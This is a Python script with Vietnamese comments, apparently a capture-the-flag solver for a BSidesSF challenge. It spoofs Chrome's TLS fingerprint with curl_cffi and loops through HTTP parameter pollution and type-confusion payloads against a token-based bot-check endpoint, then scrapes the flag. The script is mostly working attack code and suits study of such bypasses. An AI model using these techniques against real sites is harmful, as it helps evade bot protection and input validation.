import re
import time
from curl_cffi import requests

url = "https://cloudpear-6c0d149d.challenges.bsidessf.net"

# Vẫn phải giả lập Chrome 110 để đảm bảo TLS Fingerprint luôn pass (tls_ok: true)
s = requests.Session(impersonate="chrome110", verify=False)
current_ua = s.headers.get("User-Agent")
s.headers.update({"User-Agent": current_ua})

# Danh sách các "Phép thuật" biến đổi kiểu dữ liệu (Type Confusion & HPP)
hpp_payloads = [
    "ua_sha1[]=",                  # Ép kiểu Array (Trí mạng với NodeJS Express / PHP)
    "ua_sha1[]=&ua_sha1[]=",       # Mảng nhiều phần tử
    "ua_sha1[length]=0",           # Ép kiểu Object (Lừa hàm kiểm tra độ dài chuỗi)
    "ua_sha1=1&ua_sha1=2",         # Trùng lặp tham số (Parameter Pollution)
    "ua_sha1=",                    # Chuỗi rỗng
    "ua_sha1=true",                # Ép kiểu Boolean
]

print("[*] BẮT ĐẦU CHIẾN DỊCH HTTP PARAMETER POLLUTION...")

for payload in hpp_payloads:
    print("\n" + "="*50)
    print(f"[*] Đang thử vũ khí: {payload}")
    
    # 1. Bắt buộc lấy Token mới tinh cho mỗi lần thử
    res = s.get(url)
    match = re.search(r'"token":\s*"([^"]+)"', res.text)
    if not match:
        print("[-] Không lấy được token. Bỏ qua.")
        continue
    token = match.group(1)
    
    # 2. Gửi request HTTP Check nhưng NHỒI PAYLOAD thay vì mã SHA1 thật
    http_url = f"{url}/api/check/http?token={token}&{payload}"
    http_res = s.get(http_url, headers={"Referer": f"{url}/"})
    print(f"   -> HTTP RAW: {http_res.text}")
    
    # 3. Gửi TLS check bình thường (vì ta đã dùng curl_cffi lo phần này)
    tls_res = s.get(f"{url}/api/check/tls.js?token={token}&cb=ogTLSResult", headers={"Referer": f"{url}/"})
    
    # 4. Nghe ngóng động tĩnh từ Tường lửa
    for i in range(3):
        time.sleep(1)
        status_res = s.get(f"{url}/api/status?token={token}")
        data = status_res.json()
        
        if data.get("ready"):
            print(f"\n[+++] BINGO!!! TƯỜNG LỬA ĐÃ BỊ XUYÊN THỦNG BỞI PAYLOAD: {payload}")
            flag_res = s.get(f"{url}/congratulations?token={token}")
            
            # Cào lấy cờ in ra màn hình
            match_flag = re.search(r'CTF\{[^}]+\}', flag_res.text)
            if match_flag:
                print(f"\n🎉 CỜ CỦA BẠN: {match_flag.group(0)}")
            else:
                print(flag_res.text)
            exit()
            
        elif data.get("failed"):
            print(f"   -> Status: Thất bại. Firewall vẫn chống cự được payload này.")
            break # Thoát vòng lặp chờ, chuyển sang payload tiếp theo

print("\n[-] Đã thử hết kho vũ khí HPP nhưng chưa thành công. Backend này code quá cứng!")